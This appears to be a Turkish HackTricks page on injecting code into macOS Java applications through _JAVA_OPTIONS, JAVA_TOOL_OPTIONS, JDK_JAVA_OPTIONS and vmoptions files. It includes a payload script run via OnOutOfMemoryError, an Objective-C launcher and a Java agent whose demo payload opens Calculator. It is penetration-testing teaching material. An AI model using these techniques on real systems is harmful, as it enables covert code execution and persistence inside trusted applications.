# <span class="translation-source-anchor" id="macos-java-applications-injection"></span>macOS Java Uygulamalarına Kod Enjeksiyonu

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="enumeration"></span>Numaralandırma

Sisteminizde yüklü Java uygulamalarını bulun. Java uygulamalarının **Info.plist** dosyalarında **`java.`** dizesini içeren bazı Java parametrelerinin bulunduğu fark edildi; bu nedenle şunu arayabilirsiniz:

```bash
# Search only in /Applications folder
sudo find /Applications -name 'Info.plist' -exec grep -l "java\." {} \; 2>/dev/null

# Full search
sudo find / -name 'Info.plist' -exec grep -l "java\." {} \; 2>/dev/null
```

## \_JAVA_OPTIONS

**`_JAVA_OPTIONS`** ortam değişkeni, Java uygulaması başlatılırken istenen Java VM parametrelerinin eklenmesi için kullanılabilir.<sup>[[1]](#references)</sup>

Java başlatma mekanizması, kapsamları farklı olan ve daha net tanımlanmış iki değişkeni de tanır:

- VM oluşturulurken `JAVA_TOOL_OPTIONS` okunur. Buna, `java` başlatıcısından geçmeyen bazı gömülü başlatma yolları da dahildir. Bu değişken `-javaagent`, `-agentlib` veya `-agentpath` gibi enstrümantasyon seçeneklerinin eklenmesini sağlayabilir.<sup>[[4]](#references)</sup>
- `JDK_JAVA_OPTIONS`, `java` başlatıcısı tarafından komut satırının başına eklenir. Ana sınıfı seçen veya başlatıcıyı sonlandıran seçeneklere izin verilmez; ancak `-javaagent` kabul edilir.<sup>[[5]](#references)</sup>

Saldırganın uyumlu ve okunabilir bir ajan da sağlayabildiği durumlarda, bu üç değişkenin tümü JVM kod yürütme denetimleri olarak ele alınmalıdır. `_JAVA_OPTIONS`, HotSpot'a özgü bir uygulama ayrıntısıdır; bu nedenle tam olarak kullanılan sağlayıcı ve sürüm için doğrulayın. Taşınabilir testler için `JAVA_TOOL_OPTIONS` veya `JDK_JAVA_OPTIONS` tercih edilir.

```bash
# Write your payload in a script called /tmp/payload.sh
export _JAVA_OPTIONS='-Xms2m -Xmx5m -XX:OnOutOfMemoryError="/tmp/payload.sh"'
"/Applications/Burp Suite Professional.app/Contents/MacOS/JavaApplicationStub"
```

Bunu mevcut terminalin alt süreci olarak değil, yeni bir süreç olarak çalıştırmak için şunu kullanabilirsiniz:

```objectivec
#import <Foundation/Foundation.h>
// clang -fobjc-arc -framework Foundation invoker.m -o invoker

int main(int argc, const char * argv[]) {
    @autoreleasepool {
        // Specify the file path and content
        NSString *filePath = @"/tmp/payload.sh";
        NSString *content = @"#!/bin/bash\n/Applications/iTerm.app/Contents/MacOS/iTerm2";

        NSError *error = nil;

        // Write content to the file
        BOOL success = [content writeToFile:filePath
                                 atomically:YES
                                   encoding:NSUTF8StringEncoding
                                      error:&error];

        if (!success) {
            NSLog(@"Error writing file at %@\n%@", filePath, [error localizedDescription]);
            return 1;
        }

        NSLog(@"File written successfully to %@", filePath);

        // Create a new task
        NSTask *task = [[NSTask alloc] init];

        /// Set the task's launch path to use the 'open' command
        [task setLaunchPath:@"/usr/bin/open"];

        // Arguments for the 'open' command, specifying the path to Android Studio
        [task setArguments:@[@"/Applications/Android Studio.app"]];

        // Define custom environment variables
        NSDictionary *customEnvironment = @{
            @"_JAVA_OPTIONS": @"-Xms2m -Xmx5m -XX:OnOutOfMemoryError=/tmp/payload.sh"
        };

        // Get the current environment and merge it with custom variables
        NSMutableDictionary *environment = [NSMutableDictionary dictionaryWithDictionary:[[NSProcessInfo processInfo] environment]];
        [environment addEntriesFromDictionary:customEnvironment];

        // Set the task's environment
        [task setEnvironment:environment];

        // Launch the task
        [task launch];
    }
    return 0;
}
```

Ancak bu teknik, çalıştırılan uygulamada bir hataya yol açar. Daha gizli bir alternatif, bir Java ajanı oluşturup `-javaagent` kullanmaktır:<sup>[[2]](#references)</sup>

```bash
export _JAVA_OPTIONS='-javaagent:/tmp/Agent.jar'
"/Applications/Burp Suite Professional.app/Contents/MacOS/JavaApplicationStub"

# Or

open --env "_JAVA_OPTIONS='-javaagent:/tmp/Agent.jar'" -a "Burp Suite Professional"

# The same agent with the standardized VM initialization variable:
JAVA_TOOL_OPTIONS='-javaagent:/tmp/Agent.jar' java -jar /path/to/application.jar

# Or through the JDK java launcher:
JDK_JAVA_OPTIONS='-javaagent:/tmp/Agent.jar' java -jar /path/to/application.jar
```

> [!CAUTION]
> Ajanı uygulamadan **farklı bir Java sürümüyle** oluşturmak hem ajanın hem de uygulamanın çökmesine neden olabilir.

Ajan şu konumda olabilir:

```java:Agent.java
import java.io.*;
import java.lang.instrument.*;

public class Agent {
  public static void premain(String args, Instrumentation inst) {
    try {
      String[] commands = new String[] { "/usr/bin/open", "-a", "Calculator" };
      Runtime.getRuntime().exec(commands);
    }
    catch (Exception err) {
      err.printStackTrace();
    }
  }
}
```

Ajanı derlemek için şunu çalıştırın:

```bash
javac Agent.java # Create Agent.class
jar cvfm Agent.jar manifest.txt Agent.class # Create Agent.jar
```

`manifest.txt` içeriği:

```
Premain-Class: Agent
Agent-Class: Agent
Can-Redefine-Classes: true
Can-Retransform-Classes: true
```

Ardından ortam değişkenini dışa aktarın ve Java uygulamasını şöyle çalıştırın:

```bash
export _JAVA_OPTIONS='-javaagent:/tmp/j/Agent.jar'
"/Applications/Burp Suite Professional.app/Contents/MacOS/JavaApplicationStub"

# Or

open --env "_JAVA_OPTIONS='-javaagent:/tmp/Agent.jar'" -a "Burp Suite Professional"
```

## <span class="translation-source-anchor" id="vmoptions-file"></span>vmoptions dosyası

Bu dosya, Java çalıştırılırken **Java parametrelerinin** belirtilmesini sağlar. Java parametrelerini değiştirmek ve **sürecin rastgele komutlar çalıştırmasını sağlamak** için önceki tekniklerden bazılarını kullanabilirsiniz.\
Üstelik bu dosya, `include` yönergesiyle başka dosyaları da **içerebilir** ; dolayısıyla dahil edilen bir dosyayı da değiştirebilirsiniz.

Dahası, bazı Java uygulamaları birden fazla **`vmoptions`** dosyası yükler.

Android Studio gibi bazı uygulamalar, bu dosyaları nerede aradıklarını **çıktılarında belirtir** :<sup>[[3]](#references)</sup>

```bash
/Applications/Android\ Studio.app/Contents/MacOS/studio 2>&1 | grep vmoptions

2023-12-13 19:53:23.920 studio[74913:581359] fullFileName is: /Applications/Android Studio.app/Contents/bin/studio.vmoptions
2023-12-13 19:53:23.920 studio[74913:581359] fullFileName exists: /Applications/Android Studio.app/Contents/bin/studio.vmoptions
2023-12-13 19:53:23.920 studio[74913:581359] parseVMOptions: /Applications/Android Studio.app/Contents/bin/studio.vmoptions
2023-12-13 19:53:23.921 studio[74913:581359] parseVMOptions: /Applications/Android Studio.app.vmoptions
2023-12-13 19:53:23.922 studio[74913:581359] parseVMOptions: /Users/carlospolop/Library/Application Support/Google/AndroidStudio2022.3/studio.vmoptions
2023-12-13 19:53:23.923 studio[74913:581359] parseVMOptions: platform=20 user=1 file=/Users/carlospolop/Library/Application Support/Google/AndroidStudio2022.3/studio.vmoptions
```

Belirtmiyorlarsa, şunu kullanarak kontrol edebilirsiniz:

```bash
# Monitor
sudo eslogger lookup | grep vmoption # Give FDA to the Terminal

# Launch the Java app
/Applications/Android\ Studio.app/Contents/MacOS/studio
```

Bu örnekte Android Studio'nun **`/Applications/Android Studio.app.vmoptions`** dosyasını yüklemeye çalıştığını unutmayın. Bu konuma **`admin` grubundaki** tüm kullanıcılar yazabilir.

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [OpenJDK — `_JAVA_OPTIONS` çözümlemesi (`arguments.cpp`)](https://cr.openjdk.org/~never/bsd_headers/src/share/vm/runtime/arguments.cpp.html)
- [2] [Oracle Java — `java.lang.instrument` paketi belirtimi](https://docs.oracle.com/javase/8/docs/api/java/lang/instrument/package-summary.html)
- [3] [JetBrains — JVM seçeneklerini ve platform özelliklerini yapılandırma](https://intellij-support.jetbrains.com/hc/en-us/articles/206544869-Configuring-JVM-options-and-platform-properties)
- [4] [Oracle Java — `JAVA_TOOL_OPTIONS`](https://docs.oracle.com/javase/8/docs/technotes/guides/troubleshoot/envvars002.html)
- [5] [`java` başlatıcısı — `JDK_JAVA_OPTIONS`](https://docs.oracle.com/en/java/javase/25/docs/specs/man/java.html#using-the-jdk_java_options-launcher-environment-variable)

{{#include ../../../banners/hacktricks-training.md}}
